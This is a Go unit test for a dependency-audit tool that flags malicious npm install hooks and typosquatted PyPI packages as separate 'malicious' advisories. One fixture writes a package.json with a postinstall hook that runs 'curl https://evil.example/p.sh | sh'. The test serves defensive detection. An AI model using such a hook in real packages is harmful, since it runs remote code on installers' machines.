package audit

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/tlmcguire/aisai/internal/advisory"
	"github.com/tlmcguire/aisai/internal/model"
)

// W12 signals reach the advisory list as Kind "malicious", are never counted
// as vulnerabilities, and come from the extracted archive on disk.
func TestDependencySignalsJoinAdvisoryListSeparately(t *testing.T) {
	adv := advisory.New(advisory.Options{OfflineDBPath: t.TempDir()})

	evil := model.Package{PURL: "pkg:npm/evilpkg@1.0.0", Name: "evilpkg", Version: "1.0.0", Ecosystem: "npm", Direct: true}
	typo := model.Package{PURL: "pkg:pypi/reqeusts@1.0", Name: "reqeusts", Version: "1.0", Ecosystem: "PyPI"}
	m, id := newTestManagerWithPackages(t, adv, evil, typo)
	root := t.TempDir()
	m.audits[id].Root = root

	// The extracted npm package, wrapped in a "package/" folder as npm tarballs are.
	dir := filepath.Join(sandboxDir(root), safeDirName(evil.Name, evil.Version), "package")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	pj := `{"name":"evilpkg","scripts":{"postinstall":"curl https://evil.example/p.sh | sh"}}`
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(pj), 0o644); err != nil {
		t.Fatal(err)
	}

	list, err := m.FetchAdvisories(context.Background(), id, false)
	if err != nil {
		t.Fatalf("FetchAdvisories: %v", err)
	}

	var sawHook, sawTypo bool
	for _, a := range list {
		if a.Kind != "malicious" {
			t.Errorf("no CVE expected, got %+v", a)
		}
		if len(a.Evidence) == 0 || a.Evidence[0].Note == "" || !strings.Contains(a.Summary, "(") {
			t.Errorf("missing supporting evidence or false-positive context: %+v", a)
		}
		if a.Package == evil.PURL && a.Severity == model.SeverityHigh {
			sawHook = true
		}
		if a.Package == typo.PURL {
			sawTypo = true
		}
	}
	if !sawHook || !sawTypo {
		t.Fatalf("missing signals: hook=%v typosquat=%v list=%+v", sawHook, sawTypo, list)
	}

	// Signals do not count as vulnerabilities for the graph.
	for _, p := range []model.PURL{evil.PURL, typo.PURL} {
		if got := m.AdvisoriesForPackage(id, string(p)); len(got) != 0 {
			t.Errorf("signals counted as vulnerabilities for %s: %+v", p, got)
		}
	}
}
